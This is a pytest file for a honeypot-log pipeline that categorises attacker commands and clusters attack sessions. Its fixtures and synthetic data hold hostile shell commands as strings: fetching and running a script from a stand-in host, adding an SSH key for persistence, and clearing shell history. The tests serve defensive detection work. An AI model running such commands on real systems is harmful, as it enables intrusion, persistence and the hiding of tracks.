"""Unit and integration tests for Stage 2: features.py and profiling.py."""

from __future__ import annotations

import json
from pathlib import Path

import numpy as np
import pandas as pd
import pytest

from src.features import (
    PROFILING_FEATURE_COLUMNS,
    build_feature_matrix,
    categorize_subcommand,
    extract_session_features,
    split_subcommands,
    summarize_commands,
)
from src.parse_logs import parse_log_files
from src.profiling import run_profiling, save_profiling_artifacts

REPO_ROOT = Path(__file__).resolve().parents[1]
SAMPLE_LOG = REPO_ROOT / "data" / "sample" / "sample_cowrie.jsonl"


def test_command_splitting_and_categorization():
    parts = split_subcommands("cd /tmp && wget http://example.invalid/a.sh; chmod +x a.sh || history -c")
    assert len(parts) == 4
    assert "file_download" in categorize_subcommand("wget http://example.invalid/a.sh")
    assert "execution" in categorize_subcommand("chmod +x a.sh")
    assert "cleanup" in categorize_subcommand("history -c")
    assert "persistence" in categorize_subcommand("echo 'key' >> /root/.ssh/authorized_keys")
    assert "reconnaissance" in categorize_subcommand("uname -a")


def test_summarize_commands_counts_and_flags():
    cmds = [
        "uname -a",
        "wget http://example.invalid/bot.sh -O /tmp/bot.sh",
        "chmod +x /tmp/bot.sh && sh /tmp/bot.sh",
        "crontab -l",
        "export HISTFILE=/dev/null",
    ]
    summary = summarize_commands(cmds)
    assert summary["cmd_recon_count"] == 1
    assert summary["cmd_download_count"] == 1
    assert summary["cmd_execute_count"] == 2
    assert summary["cmd_persistence_count"] == 1
    assert summary["cmd_cleanup_count"] == 1
    assert summary["unique_cmd_categories"] == 5
    assert summary["has_download_cmd"] == 1
    assert summary["has_execute_cmd"] == 1
    assert summary["has_download_or_execute"] == 1


def test_extract_session_features_from_sample_log():
    sessions_df, _ = parse_log_files([SAMPLE_LOG])
    feat_df = extract_session_features(sessions_df)

    assert len(feat_df) == 5
    for col in PROFILING_FEATURE_COLUMNS:
        assert col in feat_df.columns
        assert feat_df[col].isna().sum() == 0

    by_id = feat_df.set_index("session_id")
    assert by_id.loc["sess_dropper_01", "is_telnet"] == 1
    assert by_id.loc["sess_dropper_01", "is_ssh"] == 0
    assert by_id.loc["sess_dropper_01", "has_download_cmd"] == 1
    assert by_id.loc["sess_dropper_01", "has_execute_cmd"] == 1
    assert by_id.loc["sess_scanner_01", "cmd_recon_count"] >= 4
    assert by_id.loc["sess_bruteforce_01", "num_commands"] == 0
    assert by_id.loc["sess_bruteforce_01", "failed_login_ratio"] == pytest.approx(1.0)

    X, cols = build_feature_matrix(feat_df)
    assert X.shape == (5, len(PROFILING_FEATURE_COLUMNS))
    assert cols == PROFILING_FEATURE_COLUMNS
    assert np.all(np.isfinite(X))


def _make_synthetic_sessions_for_test(n_per_group: int = 25, seed: int = 123) -> pd.DataFrame:
    rng = np.random.default_rng(seed)
    rows = []
    # Group A: brute-forcers (many failed logins, 0 commands)
    for i in range(n_per_group):
        attempts = int(rng.integers(6, 20))
        rows.append(
            {
                "session_id": f"bf_{i}",
                "protocol": "ssh",
                "src_port": int(rng.integers(30000, 60000)),
                "duration_sec": float(rng.uniform(1.0, 4.0)),
                "num_login_attempts": attempts,
                "failed_login_ratio": 1.0,
                "distinct_usernames": int(rng.integers(2, 6)),
                "login_succeeded": False,
                "num_commands": 0,
                "num_distinct_commands": 0,
                "num_failed_commands": 0,
                "mean_inter_command_sec": 0.0,
                "num_file_downloads": 0,
                "num_outbound_requests": 0,
                "commands_json": json.dumps([]),
            }
        )
    # Group B: fast recon scanners
    for i in range(n_per_group):
        cmds = ["uname -a", "cat /proc/cpuinfo", "lscpu", "free -m", "id"]
        rows.append(
            {
                "session_id": f"sc_{i}",
                "protocol": "ssh",
                "src_port": int(rng.integers(30000, 60000)),
                "duration_sec": float(rng.uniform(3.0, 6.0)),
                "num_login_attempts": 1,
                "failed_login_ratio": 0.0,
                "distinct_usernames": 1,
                "login_succeeded": True,
                "num_commands": len(cmds),
                "num_distinct_commands": len(cmds),
                "num_failed_commands": 0,
                "mean_inter_command_sec": float(rng.uniform(0.3, 0.8)),
                "num_file_downloads": 0,
                "num_outbound_requests": 0,
                "commands_json": json.dumps(cmds),
            }
        )
    # Group C: telnet droppers with download + exec + cleanup
    for i in range(n_per_group):
        cmds = [
            "cd /tmp",
            "wget http://example.invalid/m.sh -O /tmp/m.sh",
            "chmod +x /tmp/m.sh",
            "sh /tmp/m.sh",
            "history -c",
        ]
        rows.append(
            {
                "session_id": f"dr_{i}",
                "protocol": "telnet",
                "src_port": int(rng.integers(30000, 60000)),
                "duration_sec": float(rng.uniform(8.0, 15.0)),
                "num_login_attempts": 1,
                "failed_login_ratio": 0.0,
                "distinct_usernames": 1,
                "login_succeeded": True,
                "num_commands": len(cmds),
                "num_distinct_commands": len(cmds),
                "num_failed_commands": 0,
                "mean_inter_command_sec": float(rng.uniform(1.0, 2.0)),
                "num_file_downloads": 1,
                "num_outbound_requests": 0,
                "commands_json": json.dumps(cmds),
            }
        )
    return pd.DataFrame(rows)


def test_profiling_pipeline_reproducible_and_exports_artifacts(tmp_path: Path):
    df = _make_synthetic_sessions_for_test(n_per_group=25, seed=7)

    labeled1, prof1, res1, _ = run_profiling(df, k_range=(2, 3, 4, 5), seed=42)
    labeled2, prof2, res2, _ = run_profiling(df, k_range=(2, 3, 4, 5), seed=42)

    assert res1.best_k == 3
    assert res1.best_silhouette > 0.7
    assert res1.best_davies_bouldin < 1.0
    assert res1.best_k == res2.best_k
    assert np.array_equal(labeled1["cluster_id"].to_numpy(), labeled2["cluster_id"].to_numpy())
    assert len(prof1) == res1.best_k
    assert abs(sum(res1.pca_explained_variance_ratio) - 1.0) < 1e-6

    artifacts = save_profiling_artifacts(
        labeled1,
        prof1,
        res1,
        processed_output=tmp_path / "profiled.csv",
        results_dir=tmp_path / "stage2",
    )
    for name, path in artifacts.items():
        assert path.exists(), f"Missing artifact: {name}"
        assert path.stat().st_size > 0
